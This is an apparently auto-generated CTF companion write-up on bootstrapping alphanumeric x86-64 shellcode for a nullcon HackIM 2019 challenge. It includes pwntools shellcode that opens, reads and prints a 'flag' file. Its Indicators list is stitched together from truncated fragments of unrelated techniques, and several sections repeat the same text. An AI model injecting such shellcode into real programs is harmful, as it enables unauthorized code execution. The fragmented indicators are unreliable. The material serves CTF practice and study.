# CTF Pwn - ROP Chains and Shellcode - Alphanumeric Shellcode Bootstrap via push/pop When rax=0 (nullcon HackIM 2019)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AD1F19898C296454`
> Repository: ljagiello/ctf-skills
> Original path: ctf-pwn/rop-and-shellcode.md
> Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-and-shellcode.md#ret2csu-libc-csu-init-gadgets-crypto-cat
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

(easy-shell): RWX page receives attacker shellcode but every byte must be alphanumeric ([0-9A-Za-z]). Tools like basic-amd64-alphanumeric-shellcode-encoder emit self-decoding stubs but require rax + padding_len == shellcode_address at entry. When the harness enters with rax = 0 (not anywhere near the shellcode) the encoder has nothing to land on. Prepend a tiny 3-byte non-alnum-but-accepted seed — push r12; pop rax — so rax becomes a live stack/code pointer, then call the encoder with padding_len=3.

## Concept

(easy-shell): RWX page receives attacker shellcode but every byte must be alphanumeric ([0-9A-Za-z]). Tools like basic-amd64-alphanumeric-shellcode-encoder emit self-decoding stubs but require rax + padding_len == shellcode_address at entry. When the harness enters with rax = 0 (not anywhere near the shellcode) the encoder has nothing to land on. Prepend a tiny 3-byte non-alnum-but-accepted seed — push r12; pop rax — so rax becomes a live stack/code pointer, then call the encoder with padding_len=3.

## Objective

Apply the documented Alphanumeric Shellcode Bootstrap via push/pop When rax=0 (nullcon HackIM 2019) technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently reproduced or executed in a challenge environment.

## Indicators

- Limitations: edi is set via mov edi, r13d — only the lower 32 bits are written. For 64-bit first arguments, use a pop rdi; ret gadget instead. The function is called via call [r12
- ret2csu — libc csu init Gadgets (Crypto-Cat)
- Key insight: XOR is self-inverse (a ^ k ^ k = a). Choose a key that transforms all forbidden bytes into allowed ones. For simple cases, XOR with 2 or 0x41 works. For complex restri
- Bad Character Bypass via XOR Encoding in ROP (Crypto-Cat)
- Why xchg vs. leave;ret: leave; ret sets rsp = rbp — requires controlling rbp (often possible via overflow) xchg rax, esp swaps directly — requires controlling rax (via pop rax; ret
- Stack Pivot via xchg rax,esp (Crypto-Cat)
- When shellcode contains bytes filtered by the input handler (null, space, slash, colon, etc.), use sprintf() to copy individual bytes from the executable's own memory — one byte at
- sprintf() Gadget Chaining for Bad Character Bypass (PlaidCTF 2013)
- When the remote libc version is unknown, use pwntools' DynELF to resolve function addresses at runtime by leaking memory through a format string or read primitive.
- DynELF Automated Libc Discovery (RC3 CTF 2016)
- When shellcode space is severely limited (e.g., 15-16 bytes due to AES block size), use minimal register setup and avoid unnecessary instructions.
- Constrained Shellcode in Small Buffers (TUM CTF 2016)
- When to use: Need rdx = 0 for execve(path, argv, NULL) but no pop rdx; ret gadget exists in the binary. The canary verification epilogue xor rdx, fs:28h zeros RDX when the canary i
- Stack Canary XOR Epilogue as RDX Zeroing Gadget (VolgaCTF 2017)
- When the shellcode entry point has registers already initialized to useful values (e.g., eax=4 for the write syscall on x86-32, ebx=1 for stdout), exploit them to dramatically redu
- Minimal Shellcode with Pre-Initialized Registers (Square CTF 2017)
- x86-64 syscall instruction saves RIP (next instruction address) into RCX as a side effect. An 8-byte stager exploits this: execute syscall (which also triggers a read with pre-set
- Unique-Byte Shellcode via syscall RIP to RCX (HITCON 2017)
- In a tiny binary with only read syscall and no pop rax gadget, use stub_execveat (syscall 0x142/322) instead of execve (0x3b). Since read() returns bytes-read in rax, make total in
- stub execveat Syscall as execve Alternative (ASIS CTF 2018)
- (easy-shell): RWX page receives attacker shellcode but every byte must be alphanumeric ([0-9A-Za-z]). Tools like basic-amd64-alphanumeric-shellcode-encoder emit self-decoding stubs
- Alphanumeric Shellcode Bootstrap via push/pop When rax=0 (nullcon HackIM 2019)

## Tools

python, pwntools, gdb

## Phases

### analysis: Recognize Alphanumeric Shellcode Bootstrap via push/pop When rax=0 (nullcon HackIM 2019)

(easy-shell): RWX page receives attacker shellcode but every byte must be alphanumeric ([0-9A-Za-z]). Tools like basic-amd64-alphanumeric-shellcode-encoder emit self-decoding stubs but require rax + padding_len == shellcode_address at entry. When the harness enters with rax = 0 (not anywhere near the shellcode) the encoder has nothing to land on. Prepend a tiny 3-byte non-alnum-but-accepted seed — push r12; pop rax — so rax becomes a live stack/code pointer, then call the encoder with padding_len=3.

### exploitation: Alphanumeric Shellcode Bootstrap via push/pop When rax=0 (nullcon HackIM 2019)

Apply the documented alphanumeric shellcode bootstrap via push/pop when rax=0 (nullcon hackim 2019) technique with challenge-specific parameters and inspect the result.

```python
from pwn import *
context(arch='amd64')

file_name = "flag".ljust(8, '\x00')
sc = '''
    mov rax, %s
    push rax
    mov rdi, rsp
    mov rax, 2          /* open(rsp, 0) */
    mov rsi, 0
    syscall
    mov rdi, rax
    sub rsp, 0x20
    mov rsi, rsp
    mov rdx, 0x20
    mov rax, 0          /* read(fd, rsp, 0x20) */
    syscall
    mov rdi, 0
    mov rsi, rsp
    mov rdx, 0x20
    mov rax, 1          /* write(1, rsp, 0x20) */
    syscall
''' % hex(u64(file_name))
sc = asm(sc)

# push r12 (0x41 0x54) + pop rax (0x58) = 3 bytes, all happen to be alnum-safe
bootstrap = asm("push r12; pop rax;")
payload = bootstrap + alphanum_encoder(sc, 3)
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-pwn/rop-and-shellcode.md`
- Commit: `b616f89fcc3ffe8a40fbb086429a3db2a3df0b32`
- URL: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-and-shellcode.md#ret2csu-libc-csu-init-gadgets-crypto-cat
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-and-shellcode.md
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-and-shellcode.md#bad-character-bypass-via-xor-encoding-in-rop-crypto-cat
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-and-shellcode.md#stack-pivot-via-xchg-raxesp-crypto-cat
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-and-shellcode.md#sprintf-gadget-chaining-for-bad-character-bypass-plaidctf-2013
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-and-shellcode.md#dynelf-automated-libc-discovery-rc3-ctf-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-and-shellcode.md#constrained-shellcode-in-small-buffers-tum-ctf-2016
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-and-shellcode.md#stack-canary-xor-epilogue-as-rdx-zeroing-gadget-volgactf-2017
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-and-shellcode.md#minimal-shellcode-with-pre-initialized-registers-square-ctf-2017
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-and-shellcode.md#unique-byte-shellcode-via-syscall-rip-to-rcx-hitcon-2017
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-and-shellcode.md#stub-execveat-syscall-as-execve-alternative-asis-ctf-2018
- Source: https://github.com/ljagiello/ctf-skills/blob/b616f89fcc3ffe8a40fbb086429a3db2a3df0b32/ctf-pwn/rop-and-shellcode.md#alphanumeric-shellcode-bootstrap-via-pushpop-when-rax0-nullcon-hackim-2019

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
